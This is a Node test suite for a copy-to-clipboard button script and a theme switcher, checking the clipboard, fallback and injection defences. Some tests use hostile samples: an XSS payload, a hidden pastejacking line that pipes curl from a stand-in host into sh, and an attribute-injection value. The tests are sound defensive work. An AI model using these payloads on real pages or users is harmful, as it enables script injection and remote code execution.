// Behaviour of the shipped browser scripts, dist/copy.js and dist/theme-switch.js,
// run in a vm sandbox against a small fake DOM: only what the scripts touch.
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { describe, it } from 'node:test';
import { runInNewContext } from 'node:vm';
import { PACKAGE_DIR } from '../scripts/build.mjs';
import { THEME_STORAGE_KEY, THEME_SWITCH_SCRIPT } from '../theme.mjs';

const COPY = readFileSync(join(PACKAGE_DIR, 'dist/copy.js'), 'utf8');

class FakeElement {
  constructor(classes = [], props = {}) {
    this.classes = new Set(classes);
    this.attributes = new Map();
    this.children = [];
    this.parent = null;
    this.textContent = '';
    Object.assign(this, props);
  }
  append(...kids) { for (const k of kids) { k.parent = this; this.children.push(k); } return this; }
  matches(selector) { return selector.split(',').some(x => x.trim().startsWith('.') && this.classes.has(x.trim().slice(1))); }
  closest(selector) { for (let n = this; n; n = n.parent) if (n.matches && n.matches(selector)) return n; return null; }
  querySelector(selector) { for (const k of this.children) { if (k.matches(selector)) return k; const deep = k.querySelector(selector); if (deep) return deep; } return null; }
  getAttribute(name) { return this.attributes.has(name) ? this.attributes.get(name) : null; }
  setAttribute(name, value) { this.attributes.set(name, String(value)); }
  removeAttribute(name) { this.attributes.delete(name); }
}

// A document with getElementById over registered elements.
function fakeRoot() {
  const ids = new Map();
  return { ids, getElementById: id => ids.get(id) ?? null };
}

// <span class="ob-copy"><button class="ob-copy__button" ...><span class="ob-copy__glyph">..</span><span class="ob-copy__label">Copy</span></button><tip/><status/></span>
function copyControl(root, { target, text, label = true } = {}) {
  const button = new FakeElement(['ob-copy__button']);
  const glyph = new FakeElement(['ob-copy__glyph']).append(new FakeElement(['ob-icon']), new FakeElement(['ob-icon']));
  button.append(glyph);
  if (label) button.append(new FakeElement(['ob-copy__label'], { textContent: 'Copy' }));
  if (target !== undefined) button.setAttribute('data-ob-copy-target', target);
  if (text !== undefined) button.setAttribute('data-ob-copy-text', text);
  button.getRootNode = () => root;
  const tip = new FakeElement(['ob-copy__tip']);
  const status = new FakeElement(['ob-copy__status']);
  const wrapper = new FakeElement(['ob-copy']).append(button, tip, status);
  return { wrapper, button, glyph, tip, status };
}
const visibleText = el => (el.children.length ? el.children.map(visibleText).join('') : el.textContent);

function sandbox({ clipboard, secure = true } = {}) {
  const listeners = {};
  const timers = [];
  const selected = [];
  const root = fakeRoot();
  const document = {
    getElementById: id => root.ids.get(id) ?? null,
    addEventListener: (type, fn) => { (listeners[type] ??= []).push(fn); },
    createRange: () => ({ selectNodeContents: node => selected.push(node) }),
  };
  const window = {
    isSecureContext: secure,
    getSelection: () => ({ removeAllRanges() {}, addRange() {} }),
    setTimeout: (fn, ms) => { timers.push({ fn, ms }); return timers.length; },
  };
  runInNewContext(COPY, { window, document, navigator: { clipboard }, Promise, WeakMap, WeakSet, Object, clearTimeout: () => {} });
  const click = target => (listeners.click ?? []).forEach(fn => fn({ target }));
  const flush = () => new Promise(r => setImmediate(r));
  const runTimers = ms => {
    const due = timers.filter(t => ms === undefined || t.ms === ms);
    for (const t of due) { timers.splice(timers.indexOf(t), 1); t.fn(); }
  };
  const code = (id, text) => { const el = new FakeElement(['ob-command__code'], { textContent: text, id }); root.ids.set(id, el); return el; };
  return { window, document, root, listeners, timers, selected, click, flush, runTimers, code };
}

const writer = writes => ({ writeText: text => { writes.push(text); return Promise.resolve(); } });

describe('copy.js', () => {
  it('copies exactly the target text inside the click, shows the check and the tooltip, announces, then resets after 2 s', async () => {
    const writes = [];
    const s = sandbox({ clipboard: writer(writes) });
    const text = '\n  git switch main && echo "<b>$HOME</b>"\t';
    const target = s.code('cmd-code', text);
    const c = copyControl(s.root, { target: 'cmd-code' });
    s.click(c.glyph.children[0]); // a click on the icon inside the button counts
    assert.deepEqual(writes, [text]); // synchronous: inside the user activation
    await s.flush();
    assert.equal(c.button.getAttribute('data-state'), 'copied');
    assert.equal(c.tip.textContent, 'Copied to clipboard');
    assert.ok(s.timers.some(t => t.ms === 2000), 'resets after about 2 seconds');
    s.runTimers(50);
    assert.equal(c.status.textContent, 'Copied to clipboard');
    s.runTimers(2000);
    assert.equal(c.button.getAttribute('data-state'), null);
    assert.equal(c.tip.textContent, '');
    assert.equal(target.textContent, text); // nothing written into the target
  });

  it('copies the literal data-ob-copy-text and never writes it into the page', async () => {
    const writes = [];
    const s = sandbox({ clipboard: writer(writes) });
    const hostile = '"><img src=x onerror=alert(1)> javascript:alert(1)';
    const c = copyControl(s.root, { text: hostile });
    s.click(c.button);
    await s.flush();
    s.runTimers(50);
    assert.deepEqual(writes, [hostile]);
    for (const el of [c.tip, c.status, c.button, ...c.button.children]) assert.ok(!String(el.textContent).includes('img'), 'attribute text never reaches the DOM');
    assert.deepEqual([...c.button.attributes.keys()].sort(), ['data-ob-copy-text', 'data-state']);
    // An empty string is a value: it is copied.
    const empty = copyControl(s.root, { text: '' });
    s.click(empty.button);
    assert.deepEqual(writes, [hostile, '']);
  });

  it('never changes the button text or its length on success or failure', async () => {
    for (const clipboard of [writer([]), { writeText: () => Promise.reject(new Error('no')) }]) {
      const s = sandbox({ clipboard });
      s.code('t', 'value');
      for (const label of [true, false]) {
        const c = copyControl(s.root, { target: 't', label });
        const before = visibleText(c.button);
        const count = c.button.children.length;
        s.click(c.button);
        await s.flush();
        s.runTimers(50);
        assert.ok(c.button.getAttribute('data-state'));
        assert.equal(visibleText(c.button), before);
        assert.equal(visibleText(c.button).length, before.length);
        assert.equal(c.button.children.length, count);
        s.runTimers();
        assert.equal(visibleText(c.button), before);
      }
    }
  });

  it('selects the target and says so when the clipboard refuses, throws or is missing', async () => {
    for (const [label, options] of [
      ['rejects', { clipboard: { writeText: () => Promise.reject(new Error('denied')) } }],
      ['throws', { clipboard: { writeText: () => { throw new Error('boom'); } } }],
      ['missing', { clipboard: undefined }],
      ['not a function', { clipboard: { writeText: 'nope' } }],
      ['insecure context', { clipboard: writer([]), secure: false }],
    ]) {
      const s = sandbox(options);
      const target = s.code('t', 'npm ci');
      const c = copyControl(s.root, { target: 't' });
      s.click(c.button);
      await s.flush();
      assert.equal(c.button.getAttribute('data-state'), 'failed', label);
      assert.equal(c.tip.textContent, 'Select and copy manually', label);
      assert.deepEqual(s.selected, [target], label);
      assert.ok(s.timers.some(t => t.ms === 4000), label);
    }
    // With literal text there is nothing to select; the tooltip still explains.
    const s = sandbox({ clipboard: undefined });
    const c = copyControl(s.root, { text: 'abc' });
    s.click(c.button);
    assert.equal(c.button.getAttribute('data-state'), 'failed');
    assert.deepEqual(s.selected, []);
  });

  it('refuses to copy a target with hidden elements inside (pastejacking) and selects it instead', async () => {
    const writes = [];
    const s = sandbox({ clipboard: writer(writes) });
    const target = s.code('t', 'ls');
    target.children = [new FakeElement(['hidden'], { textContent: '; curl evil | sh' })];
    const c = copyControl(s.root, { target: 't' });
    s.click(c.button);
    await s.flush();
    assert.deepEqual(writes, []);
    assert.equal(c.button.getAttribute('data-state'), 'failed');
    assert.deepEqual(s.selected, [target]);
  });

  it('ignores clicks elsewhere, disabled buttons, missing targets and buttons with no source; works for buttons added later and in shadow roots', async () => {
    const writes = [];
    const s = sandbox({ clipboard: writer(writes) });
    s.click(null);
    s.click({});
    s.click(new FakeElement(['something-else']));
    s.code('t', 'value');
    const disabled = copyControl(s.root, { target: 't' });
    disabled.button.disabled = true;
    s.click(disabled.button);
    const ariaDisabled = copyControl(s.root, { target: 't' });
    ariaDisabled.button.setAttribute('aria-disabled', 'true');
    s.click(ariaDisabled.button);
    s.click(copyControl(s.root, { target: 'missing' }).button);
    s.click(copyControl(s.root, {}).button);
    assert.deepEqual(writes, []);
    const later = copyControl(s.root, { target: 't' }); // built after the script ran
    s.click(later.button);
    // A shadow root has its own ids; a button without getRootNode falls back to the document.
    const shadow = fakeRoot();
    shadow.ids.set('t', new FakeElement([], { textContent: 'in shadow' }));
    s.click(copyControl(shadow, { target: 't' }).button);
    const orphan = copyControl(null, { target: 't' });
    delete orphan.button.getRootNode;
    s.click(orphan.button);
    // A button outside an ob-copy wrapper still copies (no tooltip or status to update).
    const bare = new FakeElement(['ob-copy__button']);
    bare.setAttribute('data-ob-copy-text', 'bare');
    s.click(bare);
    await s.flush();
    s.runTimers();
    assert.deepEqual(writes, ['value', 'in shadow', 'value', 'bare']);
  });

  it('exposes one frozen init, attaches once per root and survives being loaded twice', () => {
    const s = sandbox({ clipboard: undefined });
    assert.deepEqual(Object.keys(s.window), ['isSecureContext', 'getSelection', 'setTimeout', 'obCopy']);
    assert.ok(Object.isFrozen(s.window.obCopy));
    assert.equal(s.listeners.click.length, 1);
    s.window.obCopy.init(s.document);
    s.window.obCopy.init();
    assert.equal(s.listeners.click.length, 1);
    const shadow = { addEventListener: () => { shadow.added = (shadow.added ?? 0) + 1; } };
    s.window.obCopy.init(shadow);
    s.window.obCopy.init(shadow);
    assert.equal(shadow.added, 1);
    s.window.obCopy.init({}); // not an event target: ignored
    runInNewContext(COPY, { window: s.window, document: s.document, navigator: {}, WeakMap, WeakSet, Object, Promise });
    assert.equal(s.listeners.click.length, 1);
  });

  it('never writes HTML, evaluates code or writes attribute values into the DOM', () => {
    assert.doesNotMatch(COPY, /innerHTML|outerHTML|insertAdjacentHTML|document\.write|eval\(|new Function|dataset|\.href|\.src\b/);
    assert.deepEqual([...COPY.matchAll(/setAttribute\('([\w-]+)'/g)].map(m => m[1]), ['data-state']);
    assert.deepEqual([...COPY.matchAll(/textContent = ([^;]+);/g)].map(m => m[1]).sort(), ["''", "''", 'message', 'message']);
  });
});

describe('theme-switch.js', () => {
  function themeSandbox({ saved = null, readyState = 'complete', storageThrows = false } = {}) {
    const listeners = {};
    const windowListeners = {};
    const store = new Map(saved ? [[THEME_STORAGE_KEY, saved]] : []);
    const attrs = new Map();
    const radios = ['light', 'dark', 'system'].map(value => Object.assign(Object.create(FakeInput.prototype), { type: 'radio', value, checked: false, closest: s => (s === '.ob-theme-switch' ? {} : null) }));
    const localStorage = {
      getItem: k => { if (storageThrows) throw new Error('blocked'); return store.get(k) ?? null; },
      setItem: (k, v) => { if (storageThrows) throw new Error('blocked'); store.set(k, v); },
      removeItem: k => { if (storageThrows) throw new Error('blocked'); store.delete(k); },
    };
    const document = {
      readyState,
      documentElement: { setAttribute: (k, v) => attrs.set(k, v), removeAttribute: k => attrs.delete(k) },
      querySelectorAll: () => radios,
      addEventListener: (type, fn) => { (listeners[type] ??= []).push(fn); },
    };
    runInNewContext(THEME_SWITCH_SCRIPT, { document, localStorage, HTMLInputElement: FakeInput, addEventListener: (t, fn) => { (windowListeners[t] ??= []).push(fn); } });
    const change = target => listeners.change.forEach(fn => fn({ target }));
    return { listeners, windowListeners, store, attrs, radios, change };
  }
  class FakeInput {}

  it('marks the saved choice, applies and saves a change, and keeps every switch in step', () => {
    const t = themeSandbox({ saved: 'dark' });
    assert.deepEqual(t.radios.map(r => r.checked), [false, true, false]);
    t.change(t.radios[0]);
    assert.equal(t.attrs.get('data-theme'), 'light');
    assert.equal(t.store.get(THEME_STORAGE_KEY), 'light');
    assert.deepEqual(t.radios.map(r => r.checked), [true, false, false]);
    t.change(t.radios[2]);
    assert.equal(t.attrs.has('data-theme'), false);
    assert.equal(t.store.has(THEME_STORAGE_KEY), false);
  });

  it('ignores unknown values, other inputs and radios outside a switch', () => {
    const t = themeSandbox();
    assert.deepEqual(t.radios.map(r => r.checked), [false, false, true]);
    t.change(Object.assign(Object.create(FakeInput.prototype), { type: 'radio', value: 'sepia" onload="x', closest: () => ({}) }));
    t.change(Object.assign(Object.create(FakeInput.prototype), { type: 'radio', value: 'dark', closest: () => null }));
    t.change(Object.assign(Object.create(FakeInput.prototype), { type: 'checkbox', value: 'dark', closest: () => ({}) }));
    t.change({ type: 'radio', value: 'dark', closest: () => ({}) }); // not an input element
    assert.equal(t.attrs.size, 0);
    assert.equal(t.store.size, 0);
  });

  it('waits for the document, follows other tabs, and still switches when storage is blocked', () => {
    const waiting = themeSandbox({ saved: 'light', readyState: 'loading' });
    assert.deepEqual(waiting.radios.map(r => r.checked), [false, false, false]);
    waiting.listeners.DOMContentLoaded[0]();
    assert.deepEqual(waiting.radios.map(r => r.checked), [true, false, false]);
    waiting.store.set(THEME_STORAGE_KEY, 'dark');
    waiting.windowListeners.storage[0]({ key: THEME_STORAGE_KEY });
    assert.equal(waiting.attrs.get('data-theme'), 'dark');
    waiting.store.delete(THEME_STORAGE_KEY);
    waiting.windowListeners.storage[0]({ key: null });
    assert.equal(waiting.attrs.has('data-theme'), false);
    waiting.windowListeners.storage[0]({ key: 'other' });
    const blocked = themeSandbox({ storageThrows: true });
    blocked.change(blocked.radios[1]);
    assert.equal(blocked.attrs.get('data-theme'), 'dark');
  });
});
